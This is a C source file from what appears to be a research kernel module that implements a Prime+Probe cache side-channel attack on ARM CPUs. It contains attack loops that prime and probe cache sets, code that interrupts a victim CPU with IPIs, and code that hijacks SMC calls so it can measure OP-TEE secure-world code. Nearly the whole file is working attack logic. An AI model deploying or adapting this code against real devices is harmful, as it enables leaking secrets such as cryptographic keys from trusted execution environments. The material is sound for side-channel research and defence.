#include "pp_module.h"
#include "../ppc/pp.h"
#include <linux/kthread.h>
#include <linux/completion.h>
#include <linux/delay.h> 

#define PREVENT_OPTIMIZE_OUT(var) var=*(volatile size_t*)&var;

void *get_uncached_mem( size_t size){
    printk(KERN_INFO "PP_KERN_MODULE: uncached ram not implmented\n");
    return kmalloc(size,0);
}
#define PP_ALWAYS_INLINE __attribute__((always_inline));


void static __frev_attack_itt(PpFullResult_t* fres_it,PpPrime_t** p_array,size_t reg_victim_count,size_t i )  PP_ALWAYS_INLINE;
void static __f_attack_itt(PpFullResult_t* fres_it,PpPrime_t** p_array,size_t reg_victim_count,size_t i )  PP_ALWAYS_INLINE;
void static __2_attack_itt(PpFullResult_t* fres_it,PpPrime_t** p_array,size_t reg_victim_count,size_t i )   PP_ALWAYS_INLINE;
void static __frev_p_attack_itt(PpFullResult_t* fres_it,PpPrime_t** p_array,size_t reg_victim_count,size_t i )  PP_ALWAYS_INLINE;
void static __f_p_attack_itt(PpFullResult_t* fres_it,PpPrime_t** p_array,size_t reg_victim_count,size_t i )  PP_ALWAYS_INLINE;

inline static void __f_attack_itt(PpFullResult_t* fres_it,PpPrime_t** p_array,size_t reg_victim_count,size_t i) {
   register PpPrime_t** p=&p_array[i%reg_victim_count];
   register PpPrime_t* temp_p=*p;
   temp_p=PpFullResult_probe(fres_it,temp_p);
   //p is in cache
    if(PpPrime_get_prop(temp_p,PPPRIME_WORRY_PRIME)){
        temp_p=PpPrime_prime_fast_worried(*p);
    }
    if(PpPrime_get_prop(temp_p,PPPRIME_REVERSE_DIR)){
        *p=temp_p;
    }
}
inline static void __2_attack_itt(PpFullResult_t* fres_it,PpPrime_t** p_array,size_t reg_victim_count,size_t i) {
    register PpPrime_t** p=&p_array[i%reg_victim_count];
    *p=PpPrime_probe(*p,-1);
    PpFullResult_transfer(fres_it,*p);
}
inline static void __frev_attack_itt(PpFullResult_t* fres_it,PpPrime_t** p_array,size_t reg_victim_count,size_t i){
    register PpPrime_t** p=&p_array[i%reg_victim_count];
    *p=PpFullResult_probe(fres_it,*p);
}

//With prime
inline static void __f_p_attack_itt(PpFullResult_t* fres_it,PpPrime_t** p_array,size_t reg_victim_count,size_t i) {
   register PpPrime_t** p=&p_array[i%reg_victim_count];
   PpFullResult_probe(fres_it,*p);
   PpPrime_prime_fast(*p);
}
inline static void __frev_p_attack_itt(PpFullResult_t* fres_it,PpPrime_t** p_array,size_t reg_victim_count,size_t i) {
   register PpPrime_t** p=&p_array[i%reg_victim_count];
   register PpPrime_t* temp_p=*p;
   temp_p=PpFullResult_probe(fres_it,temp_p);
   temp_p=PpPrime_prime_fast(temp_p);
   *p=temp_p;
}

//Created by attack.c 
extern void (*arch_send_call_function_single_ipi_p)(int cpu);

PP_CACHE_ALIGNED size_t attack_slow_down(struct pp_module_s * pp_module_ptr,size_t i){
    PpPrime_t** p_array=pp_module_ptr->prime_sets;
    size_t cnt=pp_module_ptr->pp_config.attack_slow_down;
    //register PpFullResult_t* res_ptr=&pp_module_ptr->result_vector[i];
    //register size_t res_vec_ind=pp_module_ptr->result_vector_cache_ind;
    //register size_t set_count=pp_module_ptr->task->llc->set_count;
    register PpPrime_t** last_p=&p_array[(i-1)%pp_module_ptr->prime_count];
    register PpPrime_t** next_p=&p_array[i%pp_module_ptr->prime_count];
    register PpPrime_t** p;
    register PpPrime_t* temp_p,*temp_p2;
    if(pp_config_preprime(pp_module_ptr))
        p=next_p;//prime the next probe entry
    else
        p=last_p;//prime the last probe entry

    temp_p=*p;
    temp_p2=temp_p;
    
    size_t curr;size_t prime_time;
    if(cnt==0)
        return i;
   
    size_t stamp=PP_TIMING_GET();
    asm volatile("IC IALLU\nDSB SY\nISB");
    //res vector is page aligned
    //using our time to detect bad result_ptr
    //id is cache set
    //each result vector entry only take one cache line
    //if((res_vec_ind+i)%set_count==(*next_p)->id){
    //    i+=1;//skipping this entry
    //}
     //priming
    curr=PP_TIMING_GET();
    if(pp_config_overprime(pp_module_ptr)){
        temp_p2=PpPrime_prime_fast_worried(temp_p);
    }
    prime_time=curr;
    curr=PP_TIMING_GET();
    prime_time=curr-prime_time;
   
    while((curr-stamp)<cnt){
        asm volatile("IC IALLU\nDSB SY\nISB");

        //checking if we have a margin before the end of the wait
        if(((curr-stamp)+prime_time)<(cnt)){
           
            //if we have a marging of at least prime_time
            if(pp_config_overprime(pp_module_ptr)){
                temp_p=temp_p2;//restarting from temp_p2
                temp_p2=PpPrime_prime_fast_worried(temp_p);
            }
        }
        curr=PP_TIMING_GET();
    }
    if(pp_config_reverse(pp_module_ptr))
        *p=temp_p2;//destination pointer
    else
        *p=temp_p;//source pointer
    return i;
}
#define IF_UNSTUCK_CHECK(param,i) if(param!=0 && i%param==0)


PpBool_t cache_unstucker(struct pp_module_s * pp_module_ptr,size_t i){
    PpBool_t out=PP_FALSE;
    if(pp_module_ptr->pp_config.victim_cache_unstucker!=0){
        if((i%pp_module_ptr->pp_config.victim_cache_unstucker)==0){
            arch_send_call_function_single_ipi_p(pp_module_ptr->pp_config.victim_cpu);
            attack_slow_down(pp_module_ptr,i);//Slow down to allow the victim to recover
            out=PP_TRUE;
        }
    }
    if(pp_module_ptr->pp_config.attack_cache_unstucker!=0){
        if((i%pp_module_ptr->pp_config.attack_cache_unstucker)==0){
                asm volatile("IC IALLU\n");
                //asm volatile("dsb SY\nISB\n");
        }
    }
    return out;
}



#define PRIME_LOOP_(func,res_size,res_array,early_finish_vol,\
    prime_array,prime_count,\
    vic_cpu,vic_unstuck_param,atk_unstuck_param,\
    pp_module_ptr)\
        while(i<res_size){\
                  func(res_it,prime_array,prime_count,i);\
                  i++;\
                  res_it=&res_array[i];\
                  if(early_finish_vol)break;\
                  IF_UNSTUCK_CHECK(atk_unstuck_param,i){\
                     asm volatile("IC IALLU\n");\
                  }\
                  IF_UNSTUCK_CHECK(vic_unstuck_param,i){\
                    arch_send_call_function_single_ipi_p(vic_cpu);\
                    attack_slow_down(pp_module_ptr,i);/*Slow down to allow the victim to recover*/\
                  }\  
        }
void report_if_table_full(struct pp_module_s* ptr){
    if(ptr->final_result_entry>=ptr->result_count){
        if(ptr->pp_config.smcc_highjack){
            ptr->attack_status=PP_ATTACK_HIGHJACKED_TABLE_FULL;
        }else{
            ptr->attack_status=PP_ATTACK_TABLE_FULL;
        }
    }
}

void   __attribute__((__noinline__)) attack_start_label_fun(void){
    asm("attack_start_label: nop\n");
}
void output_message_function(PpFullResult_t* res_array,size_t last_i){
    PREVENT_OPTIMIZE_OUT(last_i);
    PREVENT_OPTIMIZE_OUT(res_array);
    printk(KERN_INFO "PP_KERN_MODULE: output_message res_array=%lx size=%li \n",(size_t) res_array, last_i);
}
void attack_thread_closing(struct pp_module_s* ptr){
    size_t last_i=ptr->final_result_entry;
    PpFullResult_t* res_array=ptr->result_vector;
    PREVENT_OPTIMIZE_OUT(last_i);
    PREVENT_OPTIMIZE_OUT(res_array);
    printk(KERN_INFO "PP_KERN_MODULE: kthread closing res:%lu\n",last_i);
    output_message_function(res_array,last_i);
}

PP_CACHE_ALIGNED int thread_func(void* void_ptr){
    struct pp_module_s* ptr=void_ptr;
    register size_t vic_cpu=ptr->pp_config.victim_cpu;
    register int atk_unstuck_param=ptr->pp_config.attack_cache_unstucker;
    register int vic_unstuck_param=ptr->pp_config.victim_cache_unstucker;
    size_t i=0;int rollover=false;
    PREVENT_OPTIMIZE_OUT(i);//prevent optimize-out
    volatile PpFullResult_t* res_array=ptr->result_vector;
    register PpFullResult_t* res_it=&res_array[0];
    size_t result_count=ptr->result_count;
    
    //TLB refresh loop
    while(ptr->attack_status==PP_ATTACK_TLB_REFRESH_LOOP){
        ptr->result_vector[i].time_length=0xdeadbeaf;
        i+=(0x1000)/sizeof(ptr->result_vector[i]);
        if(i>=ptr->result_count){
            //ptr->result_vector_cache_ind=PpCacheDescr_index_va(ptr->task->llc,(PpVirtAddr_t)ptr->result_vector);
            i=0;
            if(!rollover)
                printf("looping around RES TLB refresh\n");
            rollover=true;
            
        }
        //usleep_range(10*10000,10*10000+1000);
    }
    //usleep_range(10*10000,10*10000+1000);
    i=0;
    PP_TIMING_INIT();
    PP_TIMING_START();
    attack_start_label_fun();
    while(ptr->attack_status==PP_ATTACK_WORKING){
        if(pp_config_reverse(ptr)){
            PRIME_LOOP_(__frev_attack_itt,result_count,res_array,ptr->attack_status!=PP_ATTACK_WORKING,
            ptr->prime_sets,ptr->prime_count,vic_cpu,vic_unstuck_param,atk_unstuck_param,ptr);
        }else{
            PRIME_LOOP_(__f_attack_itt,result_count,res_array,ptr->attack_status!=PP_ATTACK_WORKING,
            ptr->prime_sets,ptr->prime_count,vic_cpu,vic_unstuck_param,atk_unstuck_param,ptr);
        }
        //table full
        ptr->pending_result_entry=0;
        ptr->final_result_entry=i;
        report_if_table_full(ptr);
        while(ptr->attack_status==PP_ATTACK_TABLE_FULL);
    }
    
    attack_thread_closing(ptr);
    return 0;

}
//this function is call before each SMC call
int highjack_attack_pre_entry(struct pp_module_s* ptr){
    size_t i=0;
    size_t res_count=ptr->result_count;
    if(ptr->attack_status<=PP_ATTACK_STOPPED){//error code
        return 1;
    }
    
    if(ptr->attack_status==PP_ATTACK_HIGHJACK_PENDING){
        attack_start_label_fun();
        PP_TIMING_INIT();
        PP_TIMING_START();
        //refreshing all TLB (victim is stopped)
        while(1){
            ptr->result_vector[i].time_length=0xdeadbeaf;
            i+=(0x1000)/sizeof(ptr->result_vector[i]);
            if(i>=res_count){
                i=0;
                ptr->result_vector_cache_ind=PpCacheDescr_index_va(ptr->task->llc,(PpVirtAddr_t)ptr->result_vector);
                printf("looping around RES TLB refresh\n");
                break;
            }
        }
        asm volatile("MSR PMUSERENR_EL0, %0" : : "r" (1));

        printk(KERN_INFO "PP_KERN_MODULE: optee highkack complete (t=%li)\n",PP_TIMING_GET());
    }
    while(ptr->attack_status==PP_ATTACK_HIGHJACKED_TABLE_FULL){
            //stay stuck here until result table has been emptied
    };
    
    ptr->last_smcc_entry=PP_TIMING_GET();
    //a new interrupt can be sent
    ptr->attack_status=PP_ATTACK_HIGHJACKED;
    return 0;
}
//this function is called 
int single_attack_iter(struct pp_module_s* ptr){
    size_t i=ptr->final_result_entry;
    size_t count=ptr->prime_count;
    size_t res_count=ptr->result_count;
    size_t incr=0;
    PpFullResult_t* res_it=ptr->result_vector;
    if(ptr->attack_status<=PP_ATTACK_STOPPED){//error code
        return 1;
    }
    asm volatile("MSR PMUSERENR_EL0, %0" : : "r" (1));
    //ptr->attack_status=PP_ATTACK_HIGHJACKED;

    //all call when attack is working ( PP_ATTACK_HIGHJACKED/PP_ATTACK_HIGHJACK_PENDING)
    if(pp_config_reverse(ptr)){
        while(incr<count && i<res_count){
            res_it=&ptr->result_vector[i];
            __frev_attack_itt(res_it,ptr->prime_sets,count,i);
            incr++;i++;
        }
    }else{
        while(incr<count && i<res_count){
            res_it=&ptr->result_vector[i];
            __f_attack_itt(res_it,ptr->prime_sets,count,i);
            incr++;i++;
        }
    }
    ptr->final_result_entry=i;
    report_if_table_full(ptr);
    return 0;
}

uint32_t cpu(void);
void setup_highjack(struct pp_module_s* ptr);
void disable_highjack(void);
void setup_ipi_func(struct pp_module_s* ptr);
void disable_ipi_func(void);
void start_attack(struct pp_module_s* ptr){
    uint32_t cpu_id=cpu();
    if(ptr->prime_sets==NULL){
        printk(KERN_INFO "PP_KERN_MODULE: attack not initialied\n");
        return;
    }
    if(ptr->attack_status>PP_ATTACK_STOPPED && ptr->attack_status!=PP_ATTACK_TLB_REFRESH_LOOP){
        printk(KERN_INFO "PP_KERN_MODULE: attack already in progress\n");
        return;
    }

    if(ptr->pp_config.smcc_highjack){
        ptr->attack_status=PP_ATTACK_HIGHJACK_PENDING;
        printk(KERN_INFO "PP_KERN_MODULE: smcc highjack attack enabled\n");
        
    }else{
        ptr->attack_status=PP_ATTACK_WORKING;
        //printk(KERN_INFO "PP_KERN_MODULE: launching kthread on cpu=%i",ptr->pp_config.attack_cpu);
        wake_up_process(ptr->attack_thread);
        printk(KERN_INFO "PP_KERN_MODULE: attack launched on cpu=%i\n",ptr->pp_config.attack_cpu);
    }
}

void stop_attack(struct pp_module_s * ptr){
    if(ptr->attack_status==PP_ATTACK_WORKING){
         printk(KERN_INFO "PP_KERN_MODULE: stopping attack\n");
    }
    ptr->attack_status=PP_ATTACK_STOPPED;
    disable_highjack();
    disable_ipi_func();
}

PpCacheDescr_t* PpCacheDescr_sysreg_arm(void);
struct completion cache_acquire_comp;

int cache_acquire_thread_func(void* void_ptr){
    struct pp_module_s* ptr=(struct pp_module_s*) void_ptr;
    ptr->cache=PpCacheDescr_sysreg_arm();
    printk(KERN_INFO "PP_KERN_MODULE: Cache descriptor recovered\n");
    PpCacheDescr_dbg(ptr->cache);
    kthread_complete_and_exit(&cache_acquire_comp,0);
    return 0;
}

PP_CACHE_ALIGNED int highjack_do_nothing(struct pp_module_s* ptr){
    return 0;
}
void init_attack(volatile struct pp_module_s* ptr){
    struct PpTaskPrimeGenConfig_S config;
    if(ptr->attack_status==PP_ATTACK_WORKING){
        return; //exit because attack is in process
    }
    ptr->attack_status=PP_ATTACK_STOPPED;
    printk(KERN_INFO "PP_KERN_MODULE: initializing pp attack\n");
    //checking if task is initialized
    if(!ptr->task){
        //creating a thread to acquire cache info for attack
        init_completion(& cache_acquire_comp);
        struct task_struct* cache_th=kthread_create_on_cpu(
            cache_acquire_thread_func,ptr,ptr->pp_config.attack_cpu,"pp_cache%u");
        wake_up_process(cache_th);
        
        wait_for_completion(&cache_acquire_comp);//Wait for cache process to finish
        kthread_stop(cache_th);

        ptr->task=PpTask_create(ptr->cache);
        printk(KERN_INFO "PP_KERN_MODULE: Task created\n");
        PpTask_allocate(ptr->task,PP_FALSE);
        printk(KERN_INFO "PP_KERN_MODULE: Task allocated\n");
    }else{
        PpTask_reset_alloc(ptr->task);
    }
    

    config.l1_alias=ptr->pp_config.l1_alias;
    config.shuffle_mode=PP_SHUFFLE_NONE;
    config.assoc=ptr->pp_config.assoc;
    config.shuffle_mode=PpTask_ShuffleMode_decode_string(ptr->pp_config.shuffle_mode);
    printk(KERN_INFO "PP_KERN_MODULE: initializing pp prime sets\n");
    //initialiazing prime set table
    if(ptr->prime_sets!=NULL)
        kfree(ptr->prime_sets);
    if(ptr->pp_config.vic_uncached){
        ptr->prime_sets=get_uncached_mem(ptr->victims_count*sizeof(PpPrime_t*));
    }else{
        ptr->prime_sets=kmalloc(ptr->victims_count*sizeof(PpPrime_t*),0);
    }

    ptr->result_vector_cache_ind=PpCacheDescr_index_va(ptr->task->llc,(PpVirtAddr_t)ptr->result_vector);

    PpTask_new_prime_list_victimcode(ptr->task,ptr->task->llc,(const char**)ptr->victims_codes,ptr->victims_count,
    &config,ptr->prime_sets,&ptr->prime_count);
    printk(KERN_INFO "PP_KERN_MODULE: Prime set allocated count:%lu\n",ptr->prime_count);
    setup_ipi_func(ptr);
    if(!ptr->pp_config.smcc_highjack){
        //ptr->hj_post_entry_func=highjack_do_nothing;
        //ptr->hj_pre_entry_func=highjack_do_nothing;
        //setup_highjack(ptr);
        //creating attack thread
        ptr->attack_status=PP_ATTACK_TLB_REFRESH_LOOP;
        ptr->attack_thread=kthread_create_on_cpu(thread_func,ptr,ptr->pp_config.attack_cpu,"pp_attack%u");
        wake_up_process(ptr->attack_thread);
        printk(KERN_INFO "PP_KERN_MODULE: attack created on cpu=%i\n",ptr->pp_config.attack_cpu);
    }else{
        ptr->attack_status=PP_ATTACK_STOPPED;
        ptr->hj_post_entry_func=single_attack_iter;
        ptr->hj_pre_entry_func=highjack_attack_pre_entry;
        setup_highjack(ptr);
    }

}